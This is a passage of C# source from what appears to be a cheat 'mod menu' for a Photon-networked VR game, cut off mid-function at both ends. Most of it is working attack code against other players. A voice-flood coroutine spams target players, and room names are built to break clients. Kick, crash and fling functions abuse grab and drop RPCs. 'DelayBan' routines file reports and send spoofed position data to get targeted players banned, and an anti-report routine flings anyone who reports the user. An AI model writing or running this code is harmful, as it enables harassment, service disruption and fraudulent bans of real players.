                yield return new WaitForSeconds(FloodInfoSettle);
            }
            else
            {
                try { voice.Disconnect(); } catch { }

                double connectDeadline = Time.time + FloodRejoinTimeout;
                double nextConnect = Time.time + FloodConnectRetry;

                while (Time.time < connectDeadline)
                {
                    if (Time.time - started > timeout)
                    {
                        FinishVoiceFlood();
                        yield break;
                    }

                    double now = Time.time;
                    List<int> current = CurrentFloodGameTargets();
                    if (current.Count == 0)
                    {
                        // Targets left before the flood started.
                        FinishVoiceFlood();
                        yield break;
                    }
                    PumpFloodSignal(now, signalRate, signalPayload);

                    if (voice.Client == null)
                    {
                        FinishVoiceFlood();
                        yield break;
                    }

                    if (voice.Client.State == ClientState.Joined && voice.Client.CurrentRoom != null &&
                        voice.Client.CurrentRoom.PlayerCount >= 2)
                    {
                        List<int> voiceTargets = CurrentFloodVoiceTargets();
                        if (voiceTargets.Count == 0)
                        {
                            FinishVoiceFlood();
                            yield break;
                        }

                        ResetFloodVoiceTracking();
                        SendFloodClearAndInfos(voice.Client, voiceTargets, streams, viewId);
                        yield return new WaitForSeconds(FloodRejoinDelay);
                        SendFloodClearAndInfos(voice.Client, CurrentFloodVoiceTargets(), streams, viewId);
                        yield return new WaitForSeconds(FloodInfoSettle);
                        break;
                    }

                    if (voice.Client.State == ClientState.Disconnected || now >= nextConnect)
                    {
                        try { voice.ConnectAndJoinRoom(); } catch { }
                        nextConnect = now + FloodConnectRetry;
                    }

                    yield return null;
                }

                if (voice.Client == null || voice.Client.State != ClientState.Joined)
                {
                    FinishVoiceFlood();
                    yield break;
                }
            }

            double floodStart = Time.time;
            bool dropped = false;

            while (true)
            {
                double now = Time.time;
                if (now - started > timeout)
                {
                    FinishVoiceFlood();
                    yield break;
                }

                if (voice.Client == null)
                {
                    FinishVoiceFlood();
                    yield break;
                }

                List<int> currentTargets = CurrentFloodGameTargets();
                if (currentTargets.Count == 0 || now - floodStart > windowSeconds)
                    break;

                PumpFloodSignal(now, signalRate, signalPayload);

                if (voice.Client.State != ClientState.Joined)
                {
                    if (!dropped)
                    {
                        dropped = true;
                        yield return new WaitForSeconds(FloodRejoinDelay);
                        try { voice.ConnectAndJoinRoom(); } catch { }
                    }

                    if (voice.Client.State != ClientState.Joined)
                    {
                        yield return null;
                        continue;
                    }
                }

                if (dropped)
                {
                    dropped = false;
                    ResetFloodVoiceTracking();
                    SendFloodClearAndInfos(voice.Client, CurrentFloodVoiceTargets(), streams, viewId);
                    yield return new WaitForSeconds(FloodInfoSettle);
                    continue;
                }

                List<int> voiceTargets = CurrentFloodVoiceTargets();
                if (voiceTargets.Count == 0)
                {
                    yield return null;
                    continue;
                }

                bool hasNewTarget = false;
                lock (floodLock)
                {
                    foreach (int actor in voiceTargets)
                    {
                        if (!floodClearedVoices.Contains(actor) || !floodInformedVoices.Contains(actor))
                        {
                            hasNewTarget = true;
                            break;
                        }
                    }
                }
                if (hasNewTarget)
                {
                    SendFloodClearAndInfos(voice.Client, voiceTargets, streams, viewId);
                    yield return new WaitForSeconds(FloodInfoSettle);
                    continue;
                }

                double frameInterval = 1.0 / FloodFrameRate;
                int burst = 0;
                while (burst < FloodMaxBurst && TakeFloodSlot(ref floodNextFrameSlot, now, frameInterval))
                {
                    SendFloodVoiceFrame(voice.Client, voiceTargets, frame, floodSteps);
                    burst++;
                }

                yield return null;
            }

            yield return new WaitForSeconds(postWait);
            FinishVoiceFlood();
        }

        private static float notifyTime;

        public static float delay;

        public static bool kickToPublic;
        public static bool kickToModded;
        public static bool rejoinOnKick;
        public static string specificRoom;

        public static readonly string[] ScrewedRoomNames =
        {
            $"<size=999><color=#ff8000>{menuName}</color></size>",
            "<size=999><sprite index=1></size>",
            "<size=999><sprite index=2></size>",
            $"<size=999><b>{menuName}</b></size>",
            "<size=999><color=#ff0000>I</color><color=#ff8000>I</color><color=#ffff00>D</color><color=#00ff00>K</color>^2</size>",
            "<size=999><sprite index=1><sprite index=2><sprite index=3><sprite index=4><sprite index=5><sprite index=6><sprite index=7><sprite index=8><sprite index=9><sprite index=10><sprite index=11><sprite index=12><sprite index=13><sprite index=14><sprite index=15><sprite index=16></size>"
        };

        public static void KickAllToScrewedRoom(int index)
        {
            specificRoom = ScrewedRoomNames[index];
            CreateKickRoom();
        }

        public static void CreateScrewedRoom(int index) =>
            Libraries.Networking.Rooms.CreateRoom(ScrewedRoomNames[index], true, 0, JoinType.Solo, true);

        private static float kickDelay;

        private static float elevatorKickDelay;

        public static float greyZoneDelay;

        public static Coroutine wipeOverride;

        public static float spazGreyDelay;
        public static bool greyState;

        public static Coroutine partyKickDelayCoroutine;

        public static bool previousInParty;

        private static float breakDelay;

        public static bool legacyKickFreeze;

        private static bool _optimizeEvents;
        public static bool OptimizeEvents
        {
            get => _optimizeEvents;
            set
            {
                if (_optimizeEvents != value)
                {
                    _optimizeEvents = value;
                    if (_optimizeEvents)
                    {
                        if (legacyKickFreeze)
                            ViewSerialization.OverrideSerialization = () => false;
                        else
                        {
                            PhotonNetwork.SerializationRate = 2;
                            RPCFilter.FilteredRPCs["OnHandTapRPC"] = () => false;
                            RPCFilter.FilteredRPCs["RPC_UpdateCosmeticsWithTryonPacked"] = () => false;

                            ViewSerialization.OverrideSerialization = () =>
                            {
                                References.LocalRig.GetPhotonView().Serialize();
                                return true;
                            };
                        }
                    }
                    else
                    {
                        if (ViewSerialization.OverrideSerialization != null)
                            ViewSerialization.OverrideSerialization = null;

                        PhotonNetwork.SerializationRate = 10;
                        RPCFilter.FilteredRPCs.Remove("OnHandTapRPC");
                        RPCFilter.FilteredRPCs.Remove("RPC_UpdateCosmeticsWithTryonPacked");
                    }
                }
            }
        }
        public static float setMasterDelay;
        public static float rockDebounce;
        public static float slowDelay;

        public static float vibrateDelay;

        public static bool instantCreate;
        public static bool isRightHand;
        public static int amountPartying;
        public static bool waitForPlayerJoin;

        public static string partyLastCode;
        public static float partyTime;
        public static bool partyKickReconnecting;
        #endregion

        #region Methods
        public static void AlwaysGuardian() =>
            BecomeGuardian();
        public static void SetColorSelf(int color) =>
            SetMonkeBallTeams(new Dictionary<int, int> { { Networking.LocalPlayer.ActorNumber, color } });

        public static void SetColorGun(int color)
        {
            GunLibrary.Target(gunTarget =>
            {
                playerColorDelay = Time.time + 0.1f;
                if (PhotonNetwork.IsMasterClient)
                    SetMonkeBallTeams(new Dictionary<int, int> { { GetPlayerFromVRRig(gunTarget).ActorNumber, color } });
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            }, new GunLibrary.GunSettings { when = () => Time.time > playerColorDelay });
        }

        public static void SetColorAll(int color)
        {
            if (PhotonNetwork.IsMasterClient)
                SetMonkeBallTeams(ManagerRegistry.NetworkSystem.AllNetPlayers.ToDictionary(p => p.ActorNumber, p => color));
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void ApplyTeamColor(int index) => teamColorIndex = index;

        public static void TeamColorSelf() => SetColorSelf(teamColorIndex);
        public static void TeamColorGun() => SetColorGun(teamColorIndex);
        public static void TeamColorAll() => SetColorAll(teamColorIndex);

        public static void StrobeColorSelf()
        {
            if (Time.time > playerColorDelay)
            {
                playerColorDelay = Time.time + 0.1f;
                if (Networking.IsMasterClient)
                    SetColorSelf(Time.time % 0.2f > 0.1f ? 1 : 0);
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            }
        }

        public static void StrobeColorGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    if (Time.time > playerColorDelay)
                    {
                        playerColorDelay = Time.time + 0.1f;
                        if (Networking.IsMasterClient)
                            SetMonkeBallTeams(new Dictionary<int, int> { { lockTarget.GetPlayer().ActorNumber, Time.time % 0.2f > 0.1f ? 1 : 0 } });
                        else
                            Notifications.SendFormat("red", "ERROR", "You are not master client.");
                    }
                }
                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal() && !gunTarget.IsTagged())
                    {
                        if (PhotonNetwork.IsMasterClient)
                        {
                            gunLocked = true;
                            lockTarget = gunTarget;
                        }
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                        gunLocked = false;
                }
            });
        }

        public static void StrobeColorAll()
        {
            if (Time.time > playerColorDelay)
            {
                playerColorDelay = Time.time + 0.1f;
                if (Networking.IsMasterClient)
                    SetColorAll(Time.time % 0.2f > 0.1f ? 1 : 0);
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            }
        }
        public static void GuardianProtector()
        {
            if (Networking.InRoom)
            {
                if (!IsGuardian(PhotonNetwork.LocalPlayer)) return;
                foreach (TappableGuardianIdol tgi in GetAllType<TappableGuardianIdol>())
                {
                    if (!tgi.manager || !tgi.manager.photonView) continue;
                    foreach (var rig in Players.ActiveRigs)
                    {
                        if (!(!rig.isLocal && Vector3.Distance(rig.transform.position, tgi.transform.position) < 2f && Time.time > guardianProtectorDelay))
                            continue;

                        SetVelocityPlayer(rig.GetPlayer(), (rig.transform.position - tgi.transform.position).normalized * 50f);
                        guardianProtectorDelay = Time.time + 0.1f;
                    }
                }
            }
        }

        public static void GuardianKickTarget(NetPlayer target)
        {
            if (Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                VRRig rig = GetVRRigFromPlayer(target);
                SetVelocityPlayer(target, rig.transform.position.z < -28.5f ? (new Vector3(-47.82025f, 6.460508f, -29.04836f) - rig.transform.position).normalized * 50f : rig.transform.position.z < -23f ? new Vector3(-50f, 0f, 50f) : Vector3.left * 50f);
                RPCProtection();
            }
        }
        public static void GuardianKickGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > crashAllDelay)
                {
                    crashAllDelay = Time.time + 0.1f;
                    SetVelocityPlayer(lockTarget.GetPlayer(), lockTarget.transform.position.z < -28.5f ? (new Vector3(-47.82025f, 6.460508f, -29.04836f) - lockTarget.transform.position).normalized * 50f : lockTarget.transform.position.z < -23f ? new Vector3(-50f, 0f, 50f) : Vector3.left * 50f);
                    RPCProtection();
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianKickAll()
        {
            if (rightTrigger > 0.5f && Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                foreach (var rig in Players.ActiveRigs)
                {
                    if (!(!rig.isLocal))
                        continue;

                    SetVelocityPlayer(rig.GetPlayer(), rig.transform.position.z < -28.5f ? (new Vector3(-47.82025f, 6.460508f, -29.04836f) - rig.transform.position).normalized * 50f : rig.transform.position.z < -23f ? new Vector3(-50f, 0f, 50f) : Vector3.left * 50f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianKickAura()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && Vector3.Distance(rig.transform.position, References.LocalRig.transform.position) < 4f))
                GuardianKickTarget(rig.GetPlayer());
        }

        public static void GuardianKickOnTouch()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && rig.IsBeingTouched()))
                GuardianKickTarget(rig.GetPlayer());
        }

        public static void GuardianCrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (Time.time > crashAllDelay && rig.transform.position.x < -5)
            {
                crashAllDelay = Time.time + 0.1f;

                SetVelocityPlayer(target, (rig.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                RPCProtection();
            }
        }

        public static void GuardianCrashGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > crashAllDelay && lockTarget.transform.position.x < -5)
                {
                    crashAllDelay = Time.time + 0.1f;
                    SetVelocityPlayer(lockTarget.GetPlayer(), (lockTarget.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                    RPCProtection();
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianCrashAll()
        {
            if (rightTrigger > 0.5f && Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                foreach (var rig in Players.ActiveRigs)
                {
                    if (!(!rig.isLocal && rig.transform.position.x < -5))
                        continue;

                    SetVelocityPlayer(rig.GetPlayer(), (rig.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianCrashAura()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && Vector3.Distance(rig.transform.position, References.LocalRig.transform.position) < 4f))
                GuardianCrashPlayer(rig.GetPlayer());
        }

        public static void GuardianCrashOnTouch()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && rig.IsBeingTouched()))
                GuardianCrashPlayer(rig.GetPlayer());
        }

        public static void BecomeDriver()
        {
            if (PhotonNetwork.IsMasterClient)
                ManagerRegistry.VirtualStumpSerializer.SendRPC("SetTerminalControlStatus_RPC", true, true, PhotonNetwork.LocalPlayer.ActorNumber);
            else
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                return;
            }

            ManagerRegistry.VirtualStumpSerializer.photonView.OwnerActorNr = PhotonNetwork.LocalPlayer.ActorNumber;
        }
        public static void ApplyMasterVisualizationType(int index) => masterVisualizationType = index;

        public static void VisualizeMasterClient()
        {
            if (Visual.DoPerformanceCheck())
                return;

            if (Networking.IsMasterClient)
                return;

            VRRig rig = ManagerRegistry.NetworkSystem.MasterClient.VRRig();
            if (rig == null)
                return;

            long visualizeId = 2017928;
            switch (masterVisualizationType)
            {
                case 0:
                    Visual.Visualize(PrimitiveType.Sphere, rig.transform.position, Quaternion.identity, new Vector3(0.15f, 0.15f, 0.15f), Color.blue, visualizeId, 0.1f);
                    break;
                case 1:
                    Visual.Visualize(PrimitiveType.Cube, rig.transform.position, Quaternion.Euler(Time.time * 90, Time.time * 60, Time.time * 30), new Vector3(0.3f, 0.3f, 0.3f), Color.blue);
                    break;
                case 2:
                    LineRenderer line = Visual.GetLineRender();

                    line.startColor = Color.blue;
                    line.endColor = Color.blue;
                    float width = 0.025f;
                    line.startWidth = width;
                    line.endWidth = width;
                    line.SetPosition(0, rig.transform.position);
                    line.SetPosition(1, References.RightHand.position);
                    break;
            }
        }

        // The voice client joins its own room ("<pun room>_voice_"), so actor numbers there are not the
        // PUN actor numbers. Map PUN actors to voice-room actors by user id before targeting.
        private static int[] ToVoiceActors(int[] punActors)
        {
            var voiceClient = ManagerRegistry.PhotonVoiceNetwork?.Client;
            if (voiceClient == null || PhotonNetwork.CurrentRoom == null || voiceClient.CurrentRoom == null)
                return Array.Empty<int>();

            HashSet<string> userIds = new HashSet<string>();
            foreach (int actor in punActors)
            {
                Player punPlayer = PhotonNetwork.CurrentRoom.GetPlayer(actor);
                if (punPlayer != null && !string.IsNullOrEmpty(punPlayer.UserId))
                    userIds.Add(punPlayer.UserId);
            }

            return voiceClient.CurrentRoom.Players.Values
                .Where(p => userIds.Contains(p.UserId))
                .Select(p => p.ActorNumber)
                .ToArray();
        }

        private static RaiseEventOptions ToVoiceTargets(RaiseEventOptions raiseOptions)
        {
            if (raiseOptions.TargetActors != null)
            {
                int[] voiceActors = ToVoiceActors(raiseOptions.TargetActors);
                return voiceActors.Length == 0 ? null : new RaiseEventOptions { TargetActors = voiceActors };
            }

            if (raiseOptions.Receivers == ReceiverGroup.Others || raiseOptions.Receivers == ReceiverGroup.All)
                return new RaiseEventOptions { Receivers = ReceiverGroup.Others };

            return null;
        }

        public static void DelayBanGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                gunLocked = true;
                lockTarget = gunTarget;

                if (References.LocalRig.IsTagged())
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be tagged.");
                    return;
                }

                if (!lockTarget.IsTagged())
                {
                    Notifications.SendFormat("red", "ERROR", "The target must be tagged.");
                    return;
                }

                if (PhotonNetwork.IsMasterClient)
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be master client.");
                    return;
                }

                if (Time.time > reportDelay)
                {
                    reportDelay = Time.time + 0.5f;
                    GorillaPlayerScoreboardLine.ReportPlayer(lockTarget.GetPlayer().UserId, GorillaPlayerLineButton.ButtonType.Cheating, lockTarget.GetPlayer().NickName);
                }

                ViewSerialization.OverrideSerialization = () =>
                {
                    lockTarget.GetPlayer();
                    MassSerialize(true, new[] { References.LocalRig.GetPhotonView() });

                    Vector3 positionArchive = References.LocalRig.transform.position;
                    SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = PhotonNetwork.PlayerList.Where(plr => !(new[] { PhotonNetwork.MasterClient.ActorNumber, lockTarget.GetPlayer().ActorNumber }).Contains(plr.ActorNumber)).Select(plr => plr.ActorNumber).ToArray() });

                    References.LocalRig.transform.position = new Vector3(99999f, 99999f, 99999f);
                    SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { PhotonNetwork.MasterClient.ActorNumber } });

                    References.LocalRig.transform.position = lockTarget.rightHandTransform.position;
                    SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { lockTarget.GetPlayer().ActorNumber } });

                    RPCProtection();
                    References.LocalRig.transform.position = positionArchive;

                    return false;
                };
            }, new GunLibrary.GunSettings
            {
                when = () => !gunLocked,
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        ViewSerialization.OverrideSerialization = null;
                    }
                }
            });
        }

        public static void DelayBanAll()
        {
            ViewSerialization.OverrideSerialization = () =>
            {
                if (References.LocalRig.IsTagged())
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be tagged.");
                    return true;
                }

                if (PhotonNetwork.IsMasterClient)
                {
                    Notifications.SendFormat("red", "ERROR", "You must not be master client.");
                    return true;
                }

                lockTarget.GetPlayer();
                MassSerialize(true, new[] { References.LocalRig.GetPhotonView() });

                Vector3 positionArchive = References.LocalRig.transform.position;
                SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = PhotonNetwork.PlayerList.Where(player => !player.IsMasterClient && player.VRRig().IsTagged()).Select(player => player.ActorNumber).ToArray() });

                References.LocalRig.transform.position = new Vector3(99999f, 99999f, 99999f);
                SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { PhotonNetwork.MasterClient.ActorNumber } });

                foreach (NetPlayer player in ManagerRegistry.NetworkSystem.PlayerListOthers)
                {
                    VRRig rig = GetVRRigFromPlayer(player);
                    if (!player.IsMasterClient && rig.IsTagged())
                    {
                        References.LocalRig.transform.position = rig.rightHandTransform.position;
                        SendSerialize(References.LocalRig.GetPhotonView(), new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } });
                    }
                }

                RPCProtection();
                References.LocalRig.transform.position = positionArchive;

                return false;
            };
        }

        public static void GuardianObliteratePlayer(NetPlayer target)
        {
            if (Time.time > crashAllDelay)
            {
                crashAllDelay = Time.time + 0.1f;
                VRRig rig = GetVRRigFromPlayer(target);
                SetVelocityPlayer(target, (rig.transform.position.y > 55f ? Vector3.right : Vector3.up) * 50f);
                RPCProtection();
            }
        }

        public static void GuardianObliterateGun()
        {
            GunLibrary.Target(lockTarget => GuardianObliteratePlayer(lockTarget.GetPlayer()), new GunLibrary.GunSettings { locks = true });
        }

        /// <summary>
        /// Undo Guardian, Ejects you from the guardian role in the guardian gamemode.
        /// </summary>
        public static void UndoGuardian()
        {
            if (Networking.InRoom && ManagerRegistry.GorillaGameManager.GameType() == GameModeType.Guardian)
            {
                if (IsGuardian(Networking.LocalPlayer))
                    ManagerRegistry.GorillaGuardianManager.RequestEjectGuardian(Networking.LocalPlayer);
                else
                    Notifications.SendFormat("red", "ERROR", "You are not currently the guardian.");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You must be in a guardian gamemode.");
        }

        /// <summary>
        /// Guardian velocity helpers,'s Guardian Spaz/Orbit/To Point suite.
        /// Spaz throws everyone in random directions, Orbit throws everyone away from you, To Point throws everyone to your gun pointer.
        /// </summary>
        public static void GuardianSpazAll()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!(!rig.isLocal))
                    continue;

                SetVelocityPlayer(rig.GetPlayer(), Random.insideUnitSphere.normalized * 20f);
                RPCProtection();
            }
        }

        public static void GuardianSpazGun()
        {
            GunLibrary.Target(gunTarget => { SetVelocityPlayer(gunTarget.GetPlayer(), Random.insideUnitSphere.normalized * 20f); RPCProtection(); }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianOrbitGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                Vector3 direction = References.LocalRig.transform.position - gunTarget.transform.position;
                SetVelocityPlayer(gunTarget.GetPlayer(), direction.normalized * 20f);
                RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianToPointAll()
        {
            GunLibrary.Point(pointer =>
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    if (!(!rig.isLocal))
                        continue;

                    Vector3 direction = pointer.transform.position - rig.transform.position;
                    SetVelocityPlayer(rig.GetPlayer(), direction.normalized * 20f);
                    RPCProtection();
                }
            });
        }

        public static void GuardianObliterateAll()
        {
            if (rightTrigger > 0.5f)
                foreach (var rig in Players.ActiveRigs.Where(rig => !rig.isLocal))
                    GuardianObliteratePlayer(rig.GetPlayer());
        }

        public static void SetVelocityPlayer(NetPlayer victim, Vector3 velocity)
        {
            if (velocity.sqrMagnitude > 20f)
                velocity = Vector3.Normalize(velocity) * 20f;

            if (IsGuardian(Networking.LocalPlayer))
            {
                GetNetworkViewFromVRRig(GetVRRigFromPlayer(victim)).SendRPC("GrabbedByPlayer", victim, true, false, false);
                GetNetworkViewFromVRRig(GetVRRigFromPlayer(victim)).SendRPC("DroppedByPlayer", victim, velocity);
            }
            else
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
        }

        public static void SetVelocityTargetGroup(RpcTarget victim, Vector3 velocity)
        {
            if (velocity.sqrMagnitude > 20f)
                velocity = Vector3.Normalize(velocity) * 20f;

            if (IsGuardian(Networking.LocalPlayer))
            {
                switch (victim)
                {
                    case RpcTarget.All:
                        {
                            foreach (VRRig rig in Players.ActiveRigs)
                            {
                                GetNetworkViewFromVRRig(rig).SendRPC("GrabbedByPlayer", rig.GetPlayer(), true, false, false);
                                GetNetworkViewFromVRRig(rig).SendRPC("DroppedByPlayer", rig.GetPlayer(), velocity);
                            }
                            break;
                        }
                    case RpcTarget.Others:
                        {
                            foreach (var rig in Players.ActiveRigs)
                            {
                                if (!(!rig.isLocal))
                                    continue;

                                GetNetworkViewFromVRRig(rig).SendRPC("GrabbedByPlayer", rig.GetPlayer(), true, false, false);
                                GetNetworkViewFromVRRig(rig).SendRPC("DroppedByPlayer", rig.GetPlayer(), velocity);
                            }

                            break;
                        }
                    case RpcTarget.MasterClient:
                        {
                            GetNetworkViewFromVRRig(GetVRRigFromPlayer(ManagerRegistry.NetworkSystem.MasterClient)).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
                            GetNetworkViewFromVRRig(GetVRRigFromPlayer(ManagerRegistry.NetworkSystem.MasterClient)).SendRPC("DroppedByPlayer", RpcTarget.Others, velocity);
                            break;
                        }
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
        }
        public static void GuardianGrabGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (IsGuardian(Networking.LocalPlayer))
                {
                    GetNetworkViewFromVRRig(gunTarget).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
                    RPCProtection();
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");
                Grabbing.grabDelay = Time.time + 0.1f;
            }, new GunLibrary.GunSettings { when = () => Time.time > Grabbing.grabDelay });
        }

        public static void GuardianGrabAll()
        {
            if (rightGrab && Time.time > Grabbing.grabDelay)
            {
                Grabbing.grabDelay = Time.time + 0.1f;
                if (IsGuardian(Networking.LocalPlayer))
                {
                    foreach (var plr in Players.ActiveRigs)
                    {
                        if (!(!plr.isLocal))
                            continue;

                        GetNetworkViewFromVRRig(plr).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
                        RPCProtection();
                    }
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");
            }
        }
        public static void GuardianReleaseGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (IsGuardian(Networking.LocalPlayer))
                {
                    GetNetworkViewFromVRRig(gunTarget).SendRPC("DroppedByPlayer", RpcTarget.Others, new Vector3(0f, 0f, 0f));
                    RPCProtection();
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                releaseDelay = Time.time + 0.1f;
            }, new GunLibrary.GunSettings { when = () => Time.time > releaseDelay });
        }

        public static void GuardianReleaseAll()
        {
            if (rightTrigger > 0.5f && Time.time > releaseDelay)
            {
                releaseDelay = Time.time + 0.1f;
                if (IsGuardian(Networking.LocalPlayer))
                {
                    foreach (var plr in Players.ActiveRigs)
                    {
                        if (!(!plr.isLocal))
                            continue;

                        GetNetworkViewFromVRRig(plr).SendRPC("DroppedByPlayer", RpcTarget.Others, new Vector3(0f, 0f, 0f));
                        RPCProtection();
                    }
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");
            }
        }
        public static void GuardianFlingGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                SetVelocityPlayer(GetPlayerFromVRRig(gunTarget), new Vector3(0f, 19.9f, 0f));
                RPCProtection();
                flingDelay = Time.time + 0.1f;
            }, new GunLibrary.GunSettings { when = () => Time.time > flingDelay });
        }

        public static void GuardianFlingAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.1f;

                SetVelocityTargetGroup(RpcTarget.Others, new Vector3(0f, 19.9f, 0f));
                RPCProtection();
            }
        }

        public static void GuardianSpazPlayerGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), RandomVector3(50f));
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianSpazAllPlayers()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.1f;
                SetVelocityTargetGroup(RpcTarget.Others, RandomVector3(50f));
                RPCProtection();
            }
        }
        public static void AntiReportFling()
        {
            if (Time.time > antiReportFlingDelay)
            {
                Safety.AntiReport((vrrig, position) =>
                {
                    antiReportFlingDelay = Time.time + 0.1f;
                    SetVelocityPlayer(GetPlayerFromVRRig(vrrig), (vrrig.transform.position - position) * 50f);
                    Notifications.SendFormat("purple", "ANTI-REPORT", "" + GetPlayerFromVRRig(vrrig).NickName + " attempted to report you, they have been flung.");
                });
            }
        }

        public static void GuardianPhysicalFreezeGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), Vector3.zero);
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianPhysicalFreezeAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.1f;
                SetVelocityTargetGroup(RpcTarget.Others, Vector3.zero);
                RPCProtection();
            }
        }

        public static void GuardianBringPlayer(NetPlayer player)
        {
            if (Time.time > flingDelay)
            {
                SetVelocityPlayer(player, (References.BodyCollider.transform.position - GetVRRigFromPlayer(player).transform.position).normalized * 20f);
                RPCProtection();
                flingDelay = Time.time + 0.1f;
            }
        }

        public static void GuardianBringPlayerGun(NetPlayer player)
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(player, Vector3.Normalize(NewPointer.transform.position - GetVRRigFromPlayer(player).transform.position) * 50f);
                    RPCProtection();
                    flingDelay = Time.time + 0.2f;
                }
            });
        }

        public static void GuardianBringGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), (References.BodyCollider.transform.position - lockTarget.transform.position).normalized * 20f);
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianBringAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.2f;
                foreach (var plr in Players.ActiveRigs)
                {
                    if (!(!plr.isLocal))
                        continue;

                    SetVelocityPlayer(GetPlayerFromVRRig(plr), (References.BodyCollider.transform.position - plr.transform.position).normalized * 20f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianBringAwayGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), (lockTarget.transform.position - References.BodyCollider.transform.position).normalized * 20f);
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianBringAwayAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.2f;
                foreach (var plr in Players.ActiveRigs)
                {
                    if (!(!plr.isLocal))
                        continue;

                    SetVelocityPlayer(GetPlayerFromVRRig(plr), (plr.transform.position - References.BodyCollider.transform.position).normalized * 20f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianOrbitAll()
        {
            float scale = 5f;
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.2f;
                int index = 0;

                VRRig[] rigs = Players.ActiveRigs.Where(rig => !rig.isLocal).ToArray();
                foreach (VRRig rig in rigs)
                {
